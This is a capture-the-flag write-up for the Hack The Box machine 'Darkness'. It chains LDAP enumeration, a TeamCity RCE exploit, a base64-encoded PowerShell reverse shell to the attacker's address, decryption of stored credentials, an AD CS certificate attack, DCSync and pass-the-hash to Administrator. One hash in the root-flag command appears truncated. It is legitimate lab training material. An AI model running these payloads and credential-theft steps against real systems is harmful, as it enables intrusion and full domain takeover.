# Darkness — HTB Write-up

> Target: 10.129.x.x  
> Platform: Windows Server 2025 / Active Directory  
> Difficulty: Easy  
> Domain: DARKNESS.HTB

## Overview

The attack path is:

1. Anonymous LDAP DNS enumeration.
2. Discover the TeamCity virtual host devops-portal.darkness.htb.
3. Exploit TeamCity CVE-2026-63077 for unauthenticated RCE.
4. Decrypt the VCS credential stored in TeamCity configuration.
5. WinRM as l.dustiness and read user.txt.
6. Exploit AD CS with CertiGhost, CVE-2026-54121.
7. Use the DC01$ hash for DCSync and Administrator WinRM.

All commands are for the authorized HTB lab only.

## Enumeration

~~~bash
export TARGET=10.129.x.x
export LHOST=$(ip -4 addr show tun0 | awk '/inet /{print $2}' | cut -d/ -f1)

nmap -Pn -n -p- --min-rate 3000 $TARGET -oN nmap-full.txt
nmap -Pn -sC -sV -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389 $TARGET
~~~

Relevant services:

~~~text
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
389/tcp   open  ldap          Domain: DARKNESS.HTB
445/tcp   open  microsoft-ds
636/tcp   open  ssl/ldap
3268/tcp  open  ldap          Global Catalog
5985/tcp  open  http          WinRM
~~~

The web site redirects to darkness.htb:

~~~bash
echo "$TARGET darkness.htb dc01.darkness.htb" | sudo tee -a /etc/hosts
curl -i http://$TARGET/
~~~

## Anonymous LDAP and DNS Enumeration

Anonymous LDAP access is available:

~~~bash
ldapsearch -x -H ldap://$TARGET -s base -b '' \
  namingContexts defaultNamingContext
~~~

The important naming contexts are:

~~~text
DC=DARKNESS,DC=HTB
DC=DomainDnsZones,DC=DARKNESS,DC=HTB
DC=ForestDnsZones,DC=DARKNESS,DC=HTB
~~~

Enumerate DNS nodes:

~~~bash
ldapsearch -x -H ldap://$TARGET \
  -b 'DC=DomainDnsZones,DC=DARKNESS,DC=HTB' \
  '(objectClass=dnsNode)' dn
~~~

This reveals the hidden node:

~~~text
DC=devops-portal,DC=DARKNESS.HTB,CN=MicrosoftDNS,...
~~~

Its A record points to 127.0.0.1, which suggests a service behind the target's reverse proxy:

~~~bash
ldapsearch -x -H ldap://$TARGET \
  -b 'DC=devops-portal,DC=DARKNESS.HTB,CN=MicrosoftDNS,DC=DomainDnsZones,DC=DARKNESS,DC=HTB' \
  -s base '*'

echo "$TARGET devops-portal.darkness.htb" | sudo tee -a /etc/hosts
curl -i http://devops-portal.darkness.htb/
~~~

The response identifies JetBrains TeamCity:

~~~text
HTTP/1.1 401
WWW-Authenticate: Basic realm="TeamCity"
X-Powered-By: ARR/3.0
~~~

## Foothold — TeamCity CVE-2026-63077

Clone the public PoC:

~~~bash
git clone --depth 1 \
  https://github.com/sfewer-r7/CVE-2026-63077 \
  /tmp/teamcity-rce
~~~

Run a harmless command:

~~~bash
python3 /tmp/teamcity-rce/CVE-2026-63077.py \
  --cmd 'cmd /c whoami' \
  http://devops-portal.darkness.htb
~~~

The HTTP 500 response during deserialization is expected. The successful JSPWS request confirms command execution.

The command executes as:

~~~text
darkness\svc_teamcity
~~~

For an interactive shell, generate a UTF-16LE PowerShell payload and pass it with EncodedCommand:

~~~bash
python3 - <<'PY'
import base64
p = r"""$c=New-Object Net.Sockets.TCPClient('10.10.x.x',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$o=(iex $d 2>&1|Out-String);$o2=$o+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($o2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()"""
print(base64.b64encode(p.encode('utf-16le')).decode())
PY

nc -lvnp 4444
python3 /tmp/teamcity-rce/CVE-2026-63077.py \
  --cmd 'powershell -NoP -NonI -W Hidden -EncodedCommand <BASE64_PAYLOAD>' \
  http://devops-portal.darkness.htb
~~~

Replace 10.10.x.x with the VPN address.

## TeamCity Credential Discovery

Search the TeamCity configuration:

~~~powershell
Get-ChildItem C:\ProgramData\JetBrains\TeamCity -Recurse -Filter '*InfraScripts.xml' -ErrorAction SilentlyContinue
~~~

The relevant file is:

~~~text
C:\ProgramData\JetBrains\TeamCity\config\projects\PlatformEngineering\vcsRoots\PlatformEngineering_InfraScripts.xml
~~~

Read it:

~~~powershell
Get-Content 'C:\ProgramData\JetBrains\TeamCity\config\projects\PlatformEngineering\vcsRoots\PlatformEngineering_InfraScripts.xml'
~~~

It contains:

~~~xml
<param name="secure:password" value="zxx52eaeefe21fee6514a13c8559d3e28f2" />
<param name="username" value="DARKNESS\l.dustiness" />
~~~

Decrypt the TeamCity value:

~~~bash
git clone --depth 1 \
  https://github.com/0xE2/teamcity-unscrambler \
  /tmp/teamcity-unscrambler

python3 /tmp/teamcity-unscrambler/unscrambler.py \
  'zxx52eaeefe21fee6514a13c8559d3e28f2'
~~~

Password:

~~~text
k7m3np9qx2vw
~~~

Validate WinRM:

~~~bash
nxc winrm $TARGET -u l.dustiness -p 'k7m3np9qx2vw' -d DARKNESS
~~~

## User Flag

~~~bash
evil-winrm -i $TARGET -u l.dustiness -p 'k7m3np9qx2vw'
~~~

~~~powershell
whoami
Get-Content C:\Users\l.dustiness\Desktop\user.txt
~~~

~~~text
darkness\l.dustiness
xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
~~~

## AD CS Enumeration

~~~bash
certipy-ad find \
  -u 'l.dustiness@DARKNESS.HTB' \
  -p 'k7m3np9qx2vw' \
  -dc-ip $TARGET \
  -stdout > certipy.txt
~~~

Important findings:

~~~text
CA: DARKNESS-CA
CA host: DC01.DARKNESS.HTB
Enabled template: Machine
Machine template: Client Authentication enabled
Domain Users: able to create machine accounts
~~~

The Machine template has the DNS-name flags required by CertiGhost. The CA follows a requester-controlled cdc callback during certificate enrollment.

## CertiGhost — CVE-2026-54121

Clone the PoC and a recent Impacket tree:

~~~bash
git clone --depth 1 \
  https://github.com/KrakenEU/CVE-2026-54121-CertiGhost \
  /tmp/certighost

git clone --depth 1 \
  https://github.com/fortra/impacket \
  /tmp/impacket
~~~

CertiGhost needs ports 445 and 389:

~~~bash
sudo -E PYTHONPATH=/tmp/impacket \
  python3 /tmp/certighost/certighost.py \
  -d DARKNESS.HTB \
  -u l.dustiness \
  -p 'k7m3np9qx2vw' \
  --dc-ip $TARGET \
  --listener $LHOST \
  --use-ldap \
  --debug
~~~

If Kerberos reports KRB_AP_ERR_SKEW, synchronize with the DC:

~~~bash
sudo ntpdate $TARGET
~~~

Alternatively:

~~~bash
faketime -f '+8h' env PYTHONPATH=/tmp/impacket \
  python3 /tmp/certighost/certighost.py \
  -d DARKNESS.HTB -u l.dustiness -p 'k7m3np9qx2vw' \
  --dc-ip $TARGET --listener $LHOST --use-ldap
~~~

Successful output includes:

~~~text
[*] Requesting certificate (template=Machine, cdc=10.10.x.x)
[*] Saved: dc01.pfx
[*] PKINIT as DC01$
[*] Got hash for DC01$:
    DC01$:aad3b435b51404eeaad3b435b51404ee:cca8262586dc7ff885cb26a866a2dd6b
~~~

## DCSync

Use the DC01$ NT hash:

~~~bash
impacket-secretsdump \
  'DARKNESS.HTB/DC01$@10.129.x.x' \
  -hashes ':cca8262586dc7ff885cb26a866a2dd6b' \
  -just-dc-user Administrator \
  -dc-ip 10.129.x.x
~~~

Administrator NT hash:

~~~text
55beb15d8445d7d75737d417b007def8
~~~

## Root Flag

~~~bash
nxc winrm $TARGET \
  -u Administrator \
  -H 55beb15d8445d7d75737d417b007def

nxc winrm $TARGET \
  -u Administrator \
  -H 55beb15d8445d7d75737d417b007def8 \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
~~~

~~~text
xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
~~~

## Flags

| Flag | Value |
|---|---|
| User | xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx |
| Root | xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx |

## Lessons Learned

- Anonymous LDAP can expose hidden AD-integrated DNS records.
- A 127.0.0.1 DNS record may identify a reverse-proxied internal service.
- TeamCity VCS files can contain reversible encrypted credentials.
- AD CS must be assessed at the CA workflow level, not only through template ACLs.
- A forged Domain Controller certificate can lead to DCSync and full domain compromise.
- Kerberos attacks require accurate time.

## References

- https://github.com/sfewer-r7/CVE-2026-63077
- https://github.com/0xE2/teamcity-unscrambler
- https://github.com/KrakenEU/CVE-2026-54121-CertiGhost
- https://github.com/fortra/impacket
